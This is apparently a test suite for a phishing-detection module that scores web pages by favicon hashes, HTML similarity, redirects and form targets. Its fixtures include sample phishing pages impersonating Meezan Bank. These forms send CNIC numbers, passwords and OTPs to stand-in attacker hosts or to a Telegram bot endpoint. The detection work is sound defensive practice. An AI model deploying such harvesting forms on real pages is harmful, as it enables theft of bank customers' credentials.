"""Page analysis heuristics and fingerprints on sample HTML (offline, FakeFetcher)."""

import pytest

from koopa.modules.exposure.hashing import (
    favicon_dhash,
    favicon_hash,
    hamming,
    html_simhash,
    murmur3_32,
)
from koopa.modules.exposure.page import (
    FakeFetcher,
    FetchedPage,
    FetchError,
    HttpxFetcher,
    OfficialProfile,
    PageAnalyzer,
    assert_public_host,
)

OFFICIAL_ICON = b"\x00\x00\x01\x00official-meezan-icon" * 20
OTHER_ICON = b"\x89PNGsomething-else" * 10

OFFICIAL_HTML = """<html><head><title>Meezan Bank | Internet Banking</title>
<link rel="shortcut icon" href="/static/fav.ico"></head><body>
<div class="nav"><a href="/">Home</a><a href="/about">About</a></div>
<h1>Welcome to Meezan Bank Internet Banking</h1>
<form action="/auth/login" method="post">
<input name="username" placeholder="Username"><input type="password" name="password">
<button>Sign in</button></form>
<p>Pakistan's premier Islamic bank. Bank anytime, anywhere with secure online banking.</p>
<footer>Copyright Meezan Bank Limited. All rights reserved.</footer></body></html>"""

PHISH_HTML = """<html><head><title>Meezan Bank - Verify your account</title>
<link rel="icon" href="https://cdn.example/fav.ico"></head><body>
<h1>Your account is suspended</h1>
<form action="https://panel.evil-collect.top/post.php" method="POST">
<input name="cnic" placeholder="CNIC"><input type="password" name="pass">
<input name="otp" placeholder="OTP"></form></body></html>"""

GENERIC_LOGIN = """<html><head><title>Webmail</title></head><body>
<form action="/login" method="post"><input name="user"><input type="password" name="pw">
</form></body></html>"""

BLOG = """<html><head><title>Cooking with rice</title></head><body>
<article><h1>Biryani</h1><p>Rinse the rice and soak it for thirty minutes.</p></article>
</body></html>"""

PARKED = """<html><head><title>meezanbnak.com is for sale</title></head><body>
<p>This domain is for sale! Buy this domain today.</p></body></html>"""

TELEGRAM_KIT = """<html><head><title>Account update</title></head><body>
<form action="https://api.telegram.org/bot123:abc/sendMessage">
<input name="email"><input type="password" name="password"></form></body></html>"""


def test_murmur3_matches_reference_vectors():
    # values of mmh3.hash() (MurmurHash3 x86_32, seed 0)
    assert murmur3_32("foo") == -156908512
    assert murmur3_32("hello") == 613153351
    assert murmur3_32(b"") == 0
    assert murmur3_32(b"abcd" * 7 + b"xy") == 70109399
    assert favicon_hash(bytes(range(256)) * 3) == 1836528006


def test_simhash_similarity():
    a = html_simhash(OFFICIAL_HTML)
    clone = html_simhash(OFFICIAL_HTML.replace("/auth/login", "https://evil.top/x.php"))
    assert len(a) == 16
    assert hamming(a, clone) <= 6
    assert hamming(a, html_simhash(BLOG)) > 10
    assert html_simhash("") == "0" * 16


def fetcher(**pages):
    base = {
        "https://meezanbank.com/": OFFICIAL_HTML,
        "https://meezanbank.com/static/fav.ico": OFFICIAL_ICON,
    }
    return FakeFetcher({**base, **pages})


async def analyzer(f, official=True):
    a = PageAnalyzer(
        f, ["meezan bank", "meezan", "meezanbank"], official_domains=["meezanbank.com"]
    )
    if official:
        await a.profile_official(["https://meezanbank.com/"])
    return a


async def test_official_profile():
    a = await analyzer(fetcher())
    assert a.official.favicon_hashes == {favicon_hash(OFFICIAL_ICON)}
    assert "https://meezanbank.com/" in a.official.simhashes


async def test_branded_credential_harvesting_page():
    f = fetcher(
        **{
            "https://meezan-verify.top/": PHISH_HTML,
            "https://cdn.example/fav.ico": OFFICIAL_ICON,
        }
    )
    res = await (await analyzer(f)).analyze("https://meezan-verify.top/")
    assert res.live and res.title == "Meezan Bank - Verify your account"
    assert res.has_password_field and res.has_login_form
    assert res.external_form_action
    assert {"otp", "pass", "cnic"} <= set(res.sensitive_fields)
    assert "meezan bank" in res.brand_in_title
    assert res.favicon_mmh3 == favicon_hash(OFFICIAL_ICON)
    assert res.brand_visual_match and "official-favicon" in res.indicators
    assert res.credential_harvesting and res.is_phishing
    sig = res.signals()
    assert sig == {
        "live": True,
        "has_login_form": True,
        "credential_harvesting": True,
        "brand_visual_match": True,
        "valid_tls": True,
    }
    ev = res.evidence()
    assert ev["is_phishing"] and ev["form_actions"] == ["https://panel.evil-collect.top/post.php"]


async def test_cloned_page_matches_by_html_similarity():
    clone = OFFICIAL_HTML.replace("/auth/login", "https://drop.evil.top/x.php")
    f = fetcher(**{"http://meezan-online.top/": clone})
    res = await (await analyzer(f)).analyze("http://meezan-online.top/")
    assert "cloned-html" in res.indicators and res.brand_visual_match
    assert res.tls_verified is None and "valid_tls" not in res.signals()
    assert res.is_phishing


async def test_generic_login_is_not_phishing():
    f = fetcher(
        **{
            "https://mail.example.org/": GENERIC_LOGIN,
            "https://mail.example.org/favicon.ico": OTHER_ICON,
        }
    )
    res = await (await analyzer(f)).analyze("https://mail.example.org/")
    assert res.has_login_form and not res.external_form_action
    assert not res.brand_visual_match and not res.credential_harvesting
    assert not res.is_phishing
    assert res.favicon_url == "https://mail.example.org/favicon.ico"


async def test_unbranded_kit_posting_to_telegram_is_harvesting():
    f = fetcher(**{"https://acc-update.xyz/": TELEGRAM_KIT})
    res = await (await analyzer(f, official=False)).analyze("https://acc-update.xyz/")
    assert res.suspicious_form_action and res.credential_harvesting and res.is_phishing


async def test_blog_parked_and_unreachable():
    a = await analyzer(
        fetcher(**{"https://blog.example/": BLOG, "https://meezanbnak.com/": PARKED})
    )
    blog = await a.analyze("https://blog.example/")
    assert blog.live and not blog.has_login_form and not blog.is_phishing
    parked = await a.analyze("https://meezanbnak.com/")
    assert parked.parked and parked.signals().get("parked") is True
    down = await a.analyze("https://gone.example/")
    assert not down.live and down.error and not down.is_phishing


async def test_redirects_are_recorded():
    f = FakeFetcher(
        {"https://meezan-login.top/final": PHISH_HTML},
        redirects={
            "https://meezan-go.top/": "https://short.example/x",
            "https://short.example/x": "https://meezan-login.top/final",
        },
    )
    a = PageAnalyzer(f, ["meezan bank"], official_domains=["meezanbank.com"])
    res = await a.analyze("https://meezan-go.top/")
    assert res.final_url == "https://meezan-login.top/final"
    assert res.redirects == ["https://meezan-go.top/", "https://short.example/x"]
    assert res.cross_domain_redirect and "cross-domain-redirect" in res.indicators
    assert res.is_phishing  # branded login form posting off-site


async def test_redirect_to_official_site_is_not_phishing():
    f = fetcher(**{"https://meezanbank.com/": OFFICIAL_HTML})
    f.redirect_map["https://meezan-bank.pk/"] = "https://meezanbank.com/"
    res = await (await analyzer(f)).analyze("https://meezan-bank.pk/")
    assert "redirects-to-official" in res.indicators
    assert not res.credential_harvesting and not res.brand_visual_match and not res.is_phishing


async def test_meta_refresh_and_error_status():
    html = '<html><head><meta http-equiv="refresh" content="0; url=/next"></head></html>'
    page = FetchedPage(
        "https://x.example/",
        "https://x.example/",
        404,
        {"content-type": "text/html"},
        html.encode(),
    )
    res = await PageAnalyzer(FakeFetcher({"https://x.example/": page})).analyze(
        "https://x.example/"
    )
    assert not res.live and res.redirects == ["https://x.example/next"]


async def test_ssrf_guard_refuses_private_addresses():
    for host in ("127.0.0.1", "10.0.0.5", "169.254.169.254", "::1"):
        with pytest.raises(FetchError):
            await assert_public_host(host)
    await assert_public_host("93.184.216.34")
    with pytest.raises(FetchError):
        await HttpxFetcher(timeout=2).fetch("http://127.0.0.1:9/")


def _icon_png(kind: str, size: int = 32) -> bytes:
    from io import BytesIO

    from PIL import Image, ImageDraw

    img = Image.new("RGB", (size, size), "white")
    draw = ImageDraw.Draw(img)
    m = max(1, size // 8)
    if kind == "brand":
        draw.rectangle([m, m, size - 1 - m, size - 1 - m], fill=(0, 102, 204))
        draw.line([(m, m), (size - 1 - m, size - 1 - m)], fill="white", width=m)
    else:
        draw.ellipse([m, m, size - 1 - m, size - 1 - m], fill=(200, 30, 30))
        draw.rectangle([size // 3, size // 3, 2 * size // 3, 2 * size // 3], fill="black")
    buf = BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()


def test_favicon_dhash_similar_vs_different():
    brand = _icon_png("brand", 32)
    brand_small = _icon_png("brand", 16)
    other = _icon_png("other", 32)
    assert favicon_dhash(b"not an image") is None
    a, b, c = favicon_dhash(brand), favicon_dhash(brand_small), favicon_dhash(other)
    assert a and b and c
    assert hamming(a, b) <= 8
    assert hamming(a, c) > 8


async def test_similar_favicon_matches_visually():
    brand = _icon_png("brand", 32)
    brand_small = _icon_png("brand", 16)
    f = fetcher(
        **{
            "https://meezan-verify.top/": PHISH_HTML,
            "https://cdn.example/fav.ico": brand_small,
            "https://meezanbank.com/static/fav.ico": brand,
        }
    )
    res = await (await analyzer(f)).analyze("https://meezan-verify.top/")
    assert res.favicon_mmh3 == favicon_hash(brand_small)
    assert res.favicon_mmh3 not in (await analyzer(fetcher())).official.favicon_hashes
    assert res.favicon_dhash is not None
    assert res.official_favicon_distance is not None
    assert res.official_favicon_distance <= 8
    assert res.brand_visual_match and "similar-favicon" in res.indicators
    assert "official-favicon" not in res.indicators


def test_official_profile_defaults():
    profile = OfficialProfile()
    assert profile.simhash_max_distance == 6
    assert profile.favicon_max_distance == 8
